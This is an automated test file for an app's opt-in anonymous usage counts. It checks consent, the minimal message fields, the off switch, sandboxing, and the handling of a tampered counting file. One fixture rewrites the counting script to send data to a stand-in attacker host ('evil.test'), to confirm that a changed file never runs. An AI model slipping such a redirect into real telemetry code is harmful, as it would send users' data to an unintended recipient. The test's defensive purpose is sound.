// 3.4.0: anonymous counts (src/counts.js + src/counting/counting.js + counts.js
// on the page). First the rules on their own (throwaway folders), then the real
// app with a fake count service: the letter, the window's four states and every
// button. Nothing is ever sent to the real service from here.
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');

const received = [];
const fake = http.createServer((req, res) => {
  let body = '';
  req.on('data', (c) => { body += c; });
  req.on('end', () => {
    received.push({ path: req.url, method: req.method, type: req.headers['content-type'], body });
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end('{"ok":true}');
  });
});
fake.listen(0, '127.0.0.1');

const keyOf = (d) => `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
const yesterday = (() => { const d = new Date(); d.setDate(d.getDate() - 1); return keyOf(d); })();
const today = keyOf(new Date());

fake.once('listening', () => {
  process.env.SHELF_COUNT_API = `http://127.0.0.1:${fake.address().port}/count`;
  process.env.SHELF_COUNTS_LETTER = 'on';
  process.env.SHELF_COUNT_DELAY = '1200';
  const { start } = require('./lib/kit');
  const { createCounts, ADDRESS } = require('../src/counts');
  const OFFICIAL = fs.readFileSync(path.join(__dirname, '..', 'src', 'counting', 'counting.js'), 'utf8');

  start('counts', {
    prepare(data, { dir }) {
      // Used yesterday, not sent yet, letter not shown yet.
      fs.writeFileSync(path.join(dir, 'counts.json'), JSON.stringify({ used: { [yesterday]: { home: 3, library: 2, secret: 9 } } }));
    },
  }).then(async (t) => {
    const { js, click, key, step, check, until, wait, saved, toasts, clearToasts } = t;
    const dir = process.env.SHELF_TEST_DIR;
    const state = () => JSON.parse(fs.readFileSync(path.join(dir, 'counts.json'), 'utf8'));
    // until() looks inside the page; this one waits for something in the main process.
    const mainUntil = async (fn, ms = 8000) => { const end = Date.now() + ms; while (Date.now() < end) { if (fn()) return true; await wait(100); } return fn(); };
    try {
      // --- The rules, on their own ----------------------------------------------------------
      const scratch = fs.mkdtempSync(path.join(os.tmpdir(), 'shelf-counts-'));
      let on = true;
      const sent = [];
      const make = (version = '3.4.0', extra = {}) => createCounts({ dir: scratch, version, isOn: () => on, shelfSize: () => 42, send: async (b) => { sent.push(b); return true; }, platform: 'linux', ...extra });
      let c = make();
      c.setup();
      check('the official counting.js is put in the data folder', fs.readFileSync(path.join(scratch, 'counting.js'), 'utf8') === OFFICIAL);
      check('nothing is sent before the letter was shown', (await (async () => {
        fs.writeFileSync(path.join(scratch, 'counts.json'), JSON.stringify({ ...JSON.parse(fs.readFileSync(path.join(scratch, 'counts.json'), 'utf8')), used: { [yesterday]: { home: 1 } } }));
        c = make();
        return (await c.tick()) === null && sent.length === 0;
      })()));
      c.introShown();
      c.use('home');
      c.use('nonsense');
      const body = await c.tick();
      const m = JSON.parse(body || '{}');
      check('a message holds only id, version, system, shelf size and parts used', body && JSON.stringify(Object.keys(m)) === '["id","version","system","shelf","used"]'
        && /^[0-9a-f]{8}$/.test(m.id) && m.version === '3.4.0' && m.system === 'linux' && m.shelf === '11-100' && JSON.stringify(m.used) === '{"home":1}', body);
      check('today\'s counts wait for tomorrow (and unknown parts are never counted)', JSON.stringify(JSON.parse(fs.readFileSync(path.join(scratch, 'counts.json'), 'utf8')).used) === `{"${today}":{"home":1}}`);
      check('at most one message a day', (await c.tick()) === null && sent.length === 1);
      // A changed file never runs.
      fs.writeFileSync(path.join(scratch, 'counting.js'), OFFICIAL.replace("send(ADDRESS, body)", "send('https://evil.test/', body)"));
      const changed = make();
      check('a changed counting.js shows as changed', changed.status().state === 'changed');
      fs.writeFileSync(path.join(scratch, 'counts.json'), JSON.stringify({ ...JSON.parse(fs.readFileSync(path.join(scratch, 'counts.json'), 'utf8')), used: { [yesterday]: { log: 1 } } }));
      check('a changed counting.js never runs: nothing is sent', (await make().tick()) === null && sent.length === 1);
      // An update puts the official file back over a changed one.
      c = make('3.5.0');
      c.setup();
      check('an update puts the official file back', fs.readFileSync(path.join(scratch, 'counting.js'), 'utf8') === OFFICIAL && c.status().state === 'on');
      // Deleted: remembered, never put back by an update.
      fs.rmSync(path.join(scratch, 'counting.js'));
      check('a deleted counting.js shows as deleted (and is remembered)', make('3.5.0').status().state === 'deleted');
      c = make('3.6.0');
      c.setup();
      check('an update never brings a deleted file back', !fs.existsSync(path.join(scratch, 'counting.js')) && c.status().state === 'deleted');
      check('with the file deleted nothing is sent', (await c.tick()) === null && sent.length === 1);
      c.restore();
      check('"Put the file back" puts the official file back', fs.readFileSync(path.join(scratch, 'counting.js'), 'utf8') === OFFICIAL && c.status().state === 'on');
      // Off: nothing counted or sent, the random number erased.
      on = false;
      c.turnedOff();
      c.use('home');
      const st = JSON.parse(fs.readFileSync(path.join(scratch, 'counts.json'), 'utf8'));
      check('off: the random number is erased and nothing is counted', st.id === '' && JSON.stringify(st.used) === '{}' && c.status().state === 'off');
      check('off: nothing is sent', (await c.tick()) === null && sent.length === 1);
      // The box only lets out exactly the numbers, to the one address.
      const sneaky = OFFICIAL.replace('return { id, version, system, shelf, used };', 'return { id, version, system, shelf, used, extra: 1 };');
      const { runInBox } = require('../src/counts');
      const out = runInBox(sneaky, { id: 'x', version: 'v', system: 's', shelf: '0', used: {} });
      check('the closed box: counting.js has no require, process or fetch', runInBox('function count(n, s) { s("a", [typeof require, typeof process, typeof fetch].join()); return Promise.resolve(""); }', {}).asked[0][1] === 'undefined,undefined,undefined');
      check('a message that isn\'t exactly the numbers would be refused (checked before sending)', out.asked[0][1].includes('extra'));
      const test = createCounts({ dir: scratch, version: '1', isOn: () => true, shelfSize: () => 0, send: async () => true, test: true });
      check('Shelfish Test never counts', test.status().state === 'test' && (await test.tick()) === null);
      check('the address is the one written in counting.js', OFFICIAL.includes(`'${ADDRESS}'`));
      fs.rmSync(scratch, { recursive: true, force: true });

      // --- The app ------------------------------------------------------------------------------
      check('the app put counting.js in its data folder', fs.readFileSync(path.join(dir, 'counting.js'), 'utf8') === OFFICIAL);
      await step(null, 'the letter shows once, a few seconds after start', async () => {
        const ok = await until(`$('#counts').open && !!document.querySelector('#counts .counts-letter')`, 12000);
        const text = await js(`$('#counts').textContent`);
        return [ok && text.includes("Hi, I'm Yuvraj") && text.includes('Thanks, Yuvraj'), text.slice(0, 80)];
      });
      await wait(500);
      await t.shot('counts-letter');
      await step('counts:code', 'Read the code shows the counting file itself', async () => {
        await click('#counts [data-counts="code"]');
        await until(`!!document.querySelector('#counts .counts-code')`);
        const code = await js(`document.querySelector('#counts .counts-code').textContent`);
        return [code === OFFICIAL.replace(/\r\n/g, '\n'), code.slice(0, 60)]; // a <pre> turns Windows line ends into \n (GitHub's Windows checkout has them)
      });
      await wait(500);
      await t.shot('counts-code');
      await step('counts:copy', 'Copy the code copies it', async () => {
        await click('#counts [data-counts="copy"]');
        return [t.clip.text === OFFICIAL && (await js(`document.querySelector('#counts [data-counts="copy"]').textContent.trim()`)) === 'Copied', ''];
      });
      await step('counts:github', 'Open on GitHub opens this version\'s file', async () => {
        await click('#counts [data-counts="github"]');
        const ok = await mainUntil(() => t.calls.external.some((u) => /^https:\/\/github\.com\/yuvraj-malethia\/Shelfish\/blob\/v[\d.]+[^/]*\/src\/counting\/counting\.js$/.test(u)));
        return [ok, t.calls.external.slice(-1)[0]];
      });
      await step('counts:back', 'Back goes back to the letter', async () => {
        await click('#counts [data-counts="back"]');
        return until(`!!document.querySelector('#counts .counts-letter')`);
      });
      await wait(3000); // the app looks every 1.2 s here
      check('nothing is sent while the letter is open (not answered yet)', received.length === 0 && state().introSeen !== true);
      await step('counts:ok', 'OK closes it, counting stays on', async () => {
        await click('#counts [data-counts="ok"]');
        return [!(await js(`$('#counts').open`)) && state().introSeen === true && saved().settings.counting?.on !== false, JSON.stringify(saved().settings.counting || {})];
      });
      await step(null, 'the next look sends yesterday\'s counts: only numbers, to the one address', async () => {
        const ok = await mainUntil(() => received.length >= 1, 8000);
        const r = received[0] || {};
        const m = JSON.parse(r.body || '{}');
        const good = ok && r.method === 'POST' && r.type === 'application/json' && JSON.stringify(Object.keys(m)) === '["id","version","system","shelf","used"]'
          && m.used.home === 3 && m.used.library === 2 && !('secret' in m.used) && m.shelf === '11-100';
        return [good, r.body];
      });
      await wait(3000);
      check('only one message that day', received.length === 1);
      await step('menu:counts', 'Settings, Anonymous counts opens the window: it says On and when it was last sent', async () => {
        await t.viaMenu('counts');
        await until(`$('#counts').open && !!document.querySelector('#counts .counts-state.on')`);
        const text = await js(`document.querySelector('#counts .counts-state').textContent`);
        return [text.includes('Last sent'), text];
      });
      await wait(500);
      await t.shot('counts-on');
      await step('counts:sent', 'See what was sent shows the message word for word', async () => {
        await click('#counts [data-counts="sent"]');
        await until(`!!document.querySelector('#counts .counts-sent')`);
        const pre = await js(`JSON.stringify(JSON.parse(document.querySelector('#counts .counts-code').textContent))`);
        return [pre === received[0].body, pre];
      });
      await wait(500);
      await t.shot('counts-sent');
      await click('#counts [data-counts="back"]');
      await step('counts:show', 'Show the file opens its folder', async () => {
        await click('#counts [data-counts="show"]');
        return [await mainUntil(() => t.calls.showItem.some((p) => p === path.join(dir, 'counting.js'))), t.calls.showItem.slice(-1)[0]];
      });
      await step('counts:switch', 'the switch turns it off: the random number is erased', async () => {
        await click('#counts [data-counts="switch"]');
        await until(`!!document.querySelector('#counts .counts-state.off')`);
        return [saved().settings.counting.on === false && state().id === '', JSON.stringify({ on: saved().settings.counting.on, id: state().id })];
      });
      await wait(500);
      await t.shot('counts-off');
      await step(null, 'the switch turns it back on', async () => {
        await click('#counts [data-counts="switch"]');
        return [await until(`!!document.querySelector('#counts .counts-state.on')`) && saved().settings.counting.on === true, ''];
      });
      await step('counts:close', 'Done closes the window', async () => {
        await click('#counts [data-counts="close"]', { index: 1 });
        return !(await js(`$('#counts').open`));
      });
      // Changed: never runs; Put the official file back.
      fs.writeFileSync(path.join(dir, 'counting.js'), `${OFFICIAL}\n// changed\n`);
      await step('counts:restore', 'a changed file: the window says so; Put the official file back fixes it', async () => {
        await js(`openCounts(); 1`);
        const warn = await until(`!!document.querySelector('#counts .counts-state.changed')`);
        const dis = await js(`document.querySelector('#counts [data-counts="switch"]').disabled`);
        await wait(500);
      await t.shot('counts-changed');
        await click('#counts [data-counts="code"]');
        const note = await until(`!!document.querySelector('#counts .counts-note.warn')`);
        await click('#counts [data-counts="back"]');
        await click('#counts [data-counts="restore"]');
        const back = await until(`!!document.querySelector('#counts .counts-state.on')`);
        return [warn && dis && note && back && fs.readFileSync(path.join(dir, 'counting.js'), 'utf8') === OFFICIAL, JSON.stringify({ warn, dis, note, back })];
      });
      // Deleted: remembered; Put the file back.
      await key('Escape');
      fs.rmSync(path.join(dir, 'counting.js'));
      await step(null, 'a deleted file: the window says so and remembers it', async () => {
        await js(`openCounts(); 1`);
        const ok = await until(`!!document.querySelector('#counts .counts-state.deleted')`);
        await wait(500);
      await t.shot('counts-deleted');
        return [ok && state().deleted === true, JSON.stringify(state())];
      });
      await step(null, 'deleted: Put the file back puts it back and turns counting on', async () => {
        await click('#counts [data-counts="restore"]');
        const ok = await until(`!!document.querySelector('#counts .counts-state.on')`);
        return [ok && fs.existsSync(path.join(dir, 'counting.js')) && state().deleted === false, ''];
      });
      await key('Escape');
      await step('counts:off', 'the letter\'s Turn it off turns counting off, with Undo', async () => {
        await js(`openCounts('letter'); 1`);
        await until(`!!document.querySelector('#counts .counts-letter')`);
        await clearToasts();
        await click('#counts [data-counts="off"]');
        const off = await mainUntil(() => saved().settings.counting.on === false);
        const said = await toasts();
        await click('.toast button', { text: 'Undo' });
        const back = await mainUntil(() => saved().settings.counting.on === true);
        return [off && said.includes('Counting is off') && back, said];
      });
      await step(null, 'opening parts counts them (Home, Shelf, Log, Add)', async () => {
        await t.go('shelf');
        await t.go('log');
        await t.go('home');
        await js(`openEditor(null, {}); 1`);
        await t.closeDialogs();
        await wait(2600);
        const used = state().used[today] || {};
        return [used.shelf >= 1 && used.log >= 1 && used.home >= 1 && used.add >= 1, JSON.stringify(used)];
      });
    } finally {
      fake.close();
      await t.finish();
    }
  });
});
